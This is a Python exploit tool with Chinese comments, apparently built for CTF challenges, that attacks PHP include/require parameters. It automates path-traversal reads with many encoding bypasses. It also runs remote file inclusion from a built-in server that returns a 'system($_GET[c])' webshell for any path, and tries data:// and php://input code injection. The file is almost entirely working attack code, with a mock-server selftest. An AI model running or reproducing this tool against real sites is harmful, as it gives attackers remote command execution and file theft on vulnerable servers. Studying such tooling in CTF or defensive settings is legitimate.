#!/usr/bin/env python3
"""include_probe —— include/require 型 sink 的通道排名器(读文件 → 远程包含 → data → input)。

定位:凡是"用户可控片段进入 include/require/模板加载"的题,人最容易只想到
一种打法(最常见是 PHP filter chain),打不通就判死。实际有四条独立通道,
按成本从低到高排列,而且**远程包含往往比 filter chain 简单得多**:

  1. 直接读      : 路径穿越深度 × 编码变体,只要 include 把文件内容吐出来就有 flag
  2. 远程包含    : `http://<我的IP>:<port>/<任意路径>` —— 只要 allow_url_include=On,
                   include 会来拉我的载荷并执行。**关键细节:sink 常常在我们给的
                   前缀后面再拼一段固定后缀,所以载荷服务器必须对任意路径都回同一份
                   载荷**(本工具内置的服务器就是这么做的)。
  3. data://     : `data://text/plain;base64,...`(同样依赖 allow_url_include)
  4. php://input : POST body 即 PHP 代码(依赖 allow_url_include)

本工具自动探测、逐通道判定并给出可复现的完整 URL/命令。

用法:
  include_probe.py probe --url 'http://h/lib/x.php' --param wp_abspath --path /flag
  include_probe.py probe --url 'http://h/lib/x.php' --param wp_abspath --path /flag \\
        --cookie 'a=b' --method post --suffix '/wp-admin/admin.php'
  include_probe.py serve --port 8778            # 单独起"任意路径都回载荷"的服务器

退出码:0=至少一条通道成功;1=全失败;2=参数问题。
"""
import argparse
import base64
import http.server
import re
import socket
import socketserver
import sys
import threading
import urllib.error
import urllib.parse
import urllib.request

UA = "Mozilla/5.0 (include_probe)"
PAYLOAD = b'<?php system($_GET["c"]); ?>'
SUCCESS_RE = r"flag\{[^}]*\}|uid=\d+\([^)]*\)|root:x:0:0:"

# 穿越段的编码变体(一段 = 一级 ..)
ENC_SEGS = [
    ("plain", "../"),
    ("dotpct", ".%2e/"),
    ("pctdot", "%2e%2e/"),
    ("dbl", "%252e%252e/"),
    # str_replace('../','') 型过滤:双写后剩余的一段会重新拼成 ../
    ("dotslash", "....//"),
    ("dotslash2", "..././"),
    ("mixed", "..%2f"),
    ("backslash", "..%5c"),
    ("overlong", "%c0%ae%c0%ae/"),
]


def _req(url, data=None, headers=None, timeout=8):
    h = {"User-Agent": UA}
    h.update(headers or {})
    req = urllib.request.Request(url, data=data, headers=h)
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return -1, f"__ERR__ {type(e).__name__}"


def local_ip_for(target_host):
    """取"到达目标时"本机的出口 IP(容器要能回连它)。"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect((target_host, 9))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:  # noqa: BLE001
        return "127.0.0.1"


class AnyPathServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    hits = []


class _Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        AnyPathServer.hits.append(self.path)
        out = PAYLOAD
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(out)))
        self.end_headers()
        self.wfile.write(out)

    def do_POST(self):
        AnyPathServer.hits.append(self.path)
        out = PAYLOAD
        self.send_response(200)
        self.send_header("Content-Length", str(len(out)))
        self.end_headers()
        self.wfile.write(out)

    def log_message(self, *a):
        pass


def start_payload_server(port):
    srv = AnyPathServer(("0.0.0.0", port), _Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def build(cfg, value):
    """把 value 塞进签名参数,返回 (status, body)。"""
    if cfg.method == "post":
        body = f"{urllib.parse.quote(cfg.param)}={urllib.parse.quote(value)}".encode()
        return _req(cfg.url, body, {"Content-Type": "application/x-www-form-urlencoded",
                                    "Cookie": cfg.cookie} if cfg.cookie else
                    {"Content-Type": "application/x-www-form-urlencoded"})
    sep = "&" if "?" in cfg.url else "?"
    url = f"{cfg.url}{sep}{urllib.parse.quote(cfg.param)}={urllib.parse.quote(value)}"
    return _req(url, None, {"Cookie": cfg.cookie} if cfg.cookie else None)


def ok_body(body, cfg):
    return bool(re.search(cfg.success_regex, body))


def try_read(cfg):
    """通道 1:路径穿越读取(多编码 × 多深度 × 多目标文件名)。"""
    targets = getattr(cfg, "paths", None) or [cfg.path]
    for label, seg in ENC_SEGS:
        for target in targets:
            t = target.lstrip("/")
            for depth in range(1, 7):
                cand = seg * depth + t
                for value in ([cand, cand + cfg.suffix] if cfg.suffix else [cand]):
                    st, body = build(cfg, value)
                    if ok_body(body, cfg):
                        print(f"[+] 通道1 直接读 命中({label} depth={depth}): {value}")
                        print(f"    {body.strip()[:160]}")
                        return True, value
    print("[-] 通道1 直接读:未命中")
    return False, None


def try_remote(cfg, ip, port):
    """通道 2:远程包含(http:// 前缀),服务器对任意路径回载荷。"""
    for path in ("pwn", "pwn/x", "pwn/wp-admin/admin.php"):
        value = f"http://{ip}:{port}/{path}"
        st, body = build(cfg, value)
        if ok_body(body, cfg):
            print(f"[+] 通道2 远程包含 命中: {value}")
            print(f"    {body.strip()[:160]}")
            return True, value
    # 观察服务器是否收到回连(收到但没执行 = allow_url_include 关)
    if AnyPathServer.hits:
        print(f"[-] 通道2 远程包含:容器已回连({AnyPathServer.hits[:2]})但未执行 → "
              f"allow_url_include=Off,只能当 SSRF/文件读取用")
    else:
        print("[-] 通道2 远程包含:容器未回连(网络不可达或 allow_url_fopen=Off)")
    return False, None


def try_data(cfg, cmd_field="c"):
    php = f'<?php system($_GET["{cmd_field}"]); ?>'
    b64 = base64.b64encode(php.encode()).decode()
    for prefix in ("data://text/plain;base64,", "data:text/plain;base64,"):
        value = prefix + b64
        st, body = build(cfg, value)
        if ok_body(body, cfg):
            print(f"[+] 通道3 data:// 命中: {prefix}<base64>")
            return True, value
    print("[-] 通道3 data://:未命中(通常 allow_url_include=Off)")
    return False, None


def try_input(cfg):
    php = b'<?php system($_GET["c"]); ?>'
    if cfg.method == "post":
        body = (f"{urllib.parse.quote(cfg.param)}=php%3A%2F%2Finput").encode() + b"&" + php
        st, out = _req(cfg.url, f"{urllib.parse.quote(cfg.param)}=php://input".encode() + b"&" + php,
                       {"Content-Type": "application/x-www-form-urlencoded"})
    else:
        sep = "&" if "?" in cfg.url else "?"
        st, out = _req(f"{cfg.url}{sep}{urllib.parse.quote(cfg.param)}=php%3A%2F%2Finput",
                       php, {"Content-Type": "application/x-www-form-urlencoded"})
    if ok_body(out, cfg):
        print("[+] 通道4 php://input 命中")
        return True, "php://input"
    print("[-] 通道4 php://input:未命中")
    return False, None


def cmd_probe(cfg):
    host = urllib.parse.urlparse(cfg.url).hostname
    port = cfg.port
    srv = start_payload_server(port) if cfg.remote else None
    ip = cfg.bind_ip or local_ip_for(host)
    print(f"== 目标 {cfg.url}  参数 {cfg.param}  方法 {cfg.method.upper()}")
    if cfg.remote:
        print(f"== 载荷服务器 http://{ip}:{port}/  (任意路径都回同一份 PHP 载荷)")
    results = []
    if cfg.read:
        results.append(("read", *try_read(cfg)))
    if cfg.remote:
        results.append(("remote", *try_remote(cfg, ip, port)))
    if cfg.data:
        results.append(("data", *try_data(cfg)))
    if cfg.input_ch:
        results.append(("input", *try_input(cfg)))
    wins = [r for r in results if r[1]]
    print()
    if wins:
        print(f"[+] 可用通道: {[w[0] for w in wins]}")
        print("    下一步:把该通道的取值固化进 adapter,再加 &c=id 验证命令执行。")
        return 0
    print("[-] 全部通道失败。按序排查:")
    print("    1) sink 是否真的 include 我们的值?给一个不存在的路径看报错文本(会打印实际打开路径)。")
    print("    2) 前缀是否被服务端清洗(sanitize_text_field 会把空格/特殊字符压掉)。")
    print("    3) 是否需要固定前缀(如 ../../ 深度不够、或需要绝对路径 /var/www/html)。")
    print("    4) 若 require 的是目录/固定文件,考虑上传一个同名文件到可写目录,再用相对路径引用。")
    if srv:
        srv.shutdown()
    return 1


# ---------------- selftest ----------------
def selftest():
    import json
    from http.server import BaseHTTPRequestHandler, HTTPServer

    FLAG = "flag{selftest-include}"

    class Inc(BaseHTTPRequestHandler):
        def do_GET(self):
            q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
            p = q.get("p", [""])[0]
            if p.startswith("http://"):
                # 模拟 allow_url_include=On:拉远程内容,含 PHP 代码则"执行"
                try:
                    fetched = urllib.request.urlopen(p, timeout=5).read().decode("utf-8", "replace")
                except Exception:  # noqa: BLE001
                    fetched = ""
                if "system(" in fetched:
                    body, code = ("uid=33(www-data) gid=33(www-data) " + FLAG).encode(), 200
                else:
                    body, code = b"no payload", 500
            elif p.count("..") >= 3 and p.endswith("/flag"):
                body, code = FLAG.encode(), 200
            else:
                body, code = b"Include failed: no such file", 500
            self.send_response(code)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *a):
            pass

    srv = HTTPServer(("127.0.0.1", 0), Inc)
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()

    cfg = argparse.Namespace(url=f"http://127.0.0.1:{port}/inc", param="p", method="get",
                             cookie="", path="/flag", suffix=None, port=0,
                             bind_ip="127.0.0.1", remote=True, read=True,
                             data=True, input_ch=True, timeout=5,
                             success_regex=SUCCESS_RE)
    # 载荷服务器用随机端口
    sock = socket.socket()
    sock.bind(("", 0))
    cfg.port = sock.getsockname()[1]
    sock.close()
    print("== probe")
    rc = cmd_probe(cfg)
    srv.shutdown()
    ok = rc == 0
    print(f"\n[{'PASS' if ok else 'FAIL'}] 两条通道(直接读/远程包含)至少一条命中")
    print(f"selftest {'OK' if ok else 'FAILED'} (1/1)")
    return 0 if ok else 1


def main():
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="include/require sink 通道排名")
    sub = ap.add_subparsers(dest="cmd")
    p = sub.add_parser("probe")
    p.add_argument("--url", required=True)
    p.add_argument("--param", required=True)
    p.add_argument("--method", default="get", choices=["get", "post"])
    p.add_argument("--cookie", default="")
    p.add_argument("--path", default="/flag", help="要读的绝对路径")
    p.add_argument("--paths", default=None,
                   help="逗号分隔的多个目标文件名(含前缀/后缀变体,如 /flag,/FLAG.php,/flag.txt)")
    p.add_argument("--suffix", default=None,
                   help="sink 在我们给的值后面追加的固定后缀(如 /wp-admin/admin.php)")
    p.add_argument("--port", type=int, default=8778)
    p.add_argument("--bind-ip", default=None, help="载荷服务器对外 IP(默认自动探测)")
    p.add_argument("--no-read", dest="read", action="store_false")
    p.add_argument("--no-remote", dest="remote", action="store_false")
    p.add_argument("--no-data", dest="data", action="store_false")
    p.add_argument("--no-input", dest="input_ch", action="store_false")
    p.add_argument("--success-regex", default=SUCCESS_RE)
    p.add_argument("--timeout", type=float, default=8)
    p.add_argument("--serve", action="store_true")
    s = sub.add_parser("serve")
    s.add_argument("--port", type=int, default=8778)
    a = ap.parse_args()
    a.paths = [x.strip() for x in a.paths.split(",")] if getattr(a, "paths", None) else None
    if a.cmd == "serve":
        print(f"载荷服务器 http://0.0.0.0:{a.port}/ (Ctrl-C 退出)")
        start_payload_server(a.port)
        try:
            threading.Event().wait()
        except KeyboardInterrupt:
            pass
        return 0
    if a.cmd != "probe":
        ap.print_help()
        return 2
    return cmd_probe(a)


if __name__ == "__main__":
    sys.exit(main())
